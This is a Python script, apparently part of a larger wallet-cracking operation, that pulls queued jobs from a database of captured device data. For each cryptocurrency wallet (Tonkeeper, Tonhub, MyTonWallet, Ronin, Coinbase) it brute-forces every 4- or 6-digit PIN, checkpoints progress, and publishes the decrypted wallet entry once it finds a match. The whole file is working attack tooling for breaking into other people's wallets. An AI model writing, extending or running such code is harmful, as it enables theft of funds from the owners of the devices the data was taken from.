#!/usr/bin/env python3
"""纯数字密码。一个钱包一个定时任务：

  python3 crack_digit.py --wallet tonkeeper
  python3 crack_digit.py --wallet tonhub
  python3 crack_digit.py --wallet mytonwallet
  python3 crack_digit.py --wallet ronin
  python3 crack_digit.py --wallet coinbase

位数在任务行 pin_length：4 位或 6 位。互不等待。
"""
import argparse
import sys
from pathlib import Path

from crack_common import (
    DIGIT,
    PIN_CRON_STOP,
    check_prepared,
    connect,
    load_payload,
    mark,
    prepare_digit,
    publish_success,
    read_digit_flag,
    try_wallet,
    write_crack,
    write_digit_flag,
)


def replay_done(cur, wallet):
    """密码已经写上、但上次入库通知崩了的任务，用已有密码再走一遍。"""
    cur.execute(
        "SELECT id, device_id, uuid, war_path, password, wallet FROM war_password_jobs "
        "WHERE wallet=%s AND kind IN ('digit','kbd') AND status='done' AND password<>''",
        (wallet,),
    )
    for job in cur.fetchall():
        marker = Path(job["war_path"]) / ("ingested_%s.ok" % wallet)
        if marker.is_file():
            continue
        print("replay", wallet, job["id"], file=sys.stderr)
        try:
            data, payload = load_payload(job["war_path"])
        except Exception as e:
            print("replay payload", e, file=sys.stderr)
            continue
        ok, entry = try_wallet(data, wallet, job["password"])
        if not ok:
            print("replay decrypt failed", wallet, file=sys.stderr)
            continue
        publish_success(job, job["password"], entry, payload)


def pins(length):
    width = int(length)
    for i in range(10 ** width):
        yield str(i).zfill(width)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--wallet", required=True, choices=sorted(DIGIT))
    args = ap.parse_args()
    wallet = args.wallet
    conn = connect()
    cur = conn.cursor()
    replay_done(cur, wallet)
    cur.execute(
        "SELECT id, device_id, uuid, war_path, pin_length, wallet, password, status, "
        "TIMESTAMPDIFF(SECOND, updated_at, NOW()) AS age FROM war_password_jobs "
        "WHERE wallet=%s AND kind IN ('digit','kbd') AND status IN ('pending','running') ORDER BY id LIMIT 1",
        (wallet,),
    )
    job = cur.fetchone()
    if not job:
        print("no pending", wallet)
        return 0
    if wallet in PIN_CRON_STOP and read_digit_flag(job["device_id"], wallet) == "1":
        cur.execute(
            "UPDATE war_password_jobs SET status='done', updated_at=NOW() WHERE id=%s AND status<>'done'",
            (job["id"],),
        )
        print("skip flag 1", wallet, job["id"])
        return 0
    length = int(job["pin_length"] or DIGIT[wallet])
    saved = str(job.get("password") or "")
    if job["status"] == "running" and saved.isdigit() and len(saved) == length and int(job.get("age") or 9999) < 90:
        print("still running", wallet, saved, file=sys.stderr)
        return 0
    if job["status"] == "pending":
        cur.execute(
            "UPDATE war_password_jobs SET status='running', updated_at=NOW() WHERE id=%s AND status='pending'",
            (job["id"],),
        )
        if cur.rowcount != 1:
            print("job taken", job["id"])
            return 0
    start = int(saved) + 1 if saved.isdigit() and len(saved) == length else 0
    print("job", job["id"], wallet, "len", length, "from", str(start).zfill(length), job["war_path"], file=sys.stderr)
    try:
        data, payload = load_payload(job["war_path"])
    except Exception as e:
        mark(cur, job["id"], "failed", "")
        print("payload", e, file=sys.stderr)
        return 1
    prepared = prepare_digit(data, wallet)
    found = ""
    entry = {}
    width = int(length)
    for i in range(start, 10 ** width):
        pin = str(i).zfill(width)
        if prepared:
            ok, entry = check_prepared(prepared, pin)
        else:
            ok, entry = try_wallet(data, wallet, pin)
        if ok:
            found = pin
            break
        if wallet in PIN_CRON_STOP and i % 100 == 0 and read_digit_flag(job["device_id"], wallet) == "1":
            print("stop flag 1", wallet, pin, file=sys.stderr)
            return 0
        if i % 100 == 0:
            cur.execute(
                "UPDATE war_password_jobs SET password=%s, status='running', updated_at=NOW() WHERE id=%s",
                (pin, job["id"]),
            )
        if i % 1000 == 0:
            print(wallet, pin, file=sys.stderr)
    if found:
        mark(cur, job["id"], "done", found)
        publish_success(job, found, entry, payload)
        write_digit_flag(job["device_id"], wallet, "1")
        print("done", wallet, found)
        return 0
    mark(cur, job["id"], "failed", "")
    write_crack(payload, wallet, {"status": "failed", "password": ""})
    print("failed", wallet)
    return 0


if __name__ == "__main__":
    sys.exit(main())
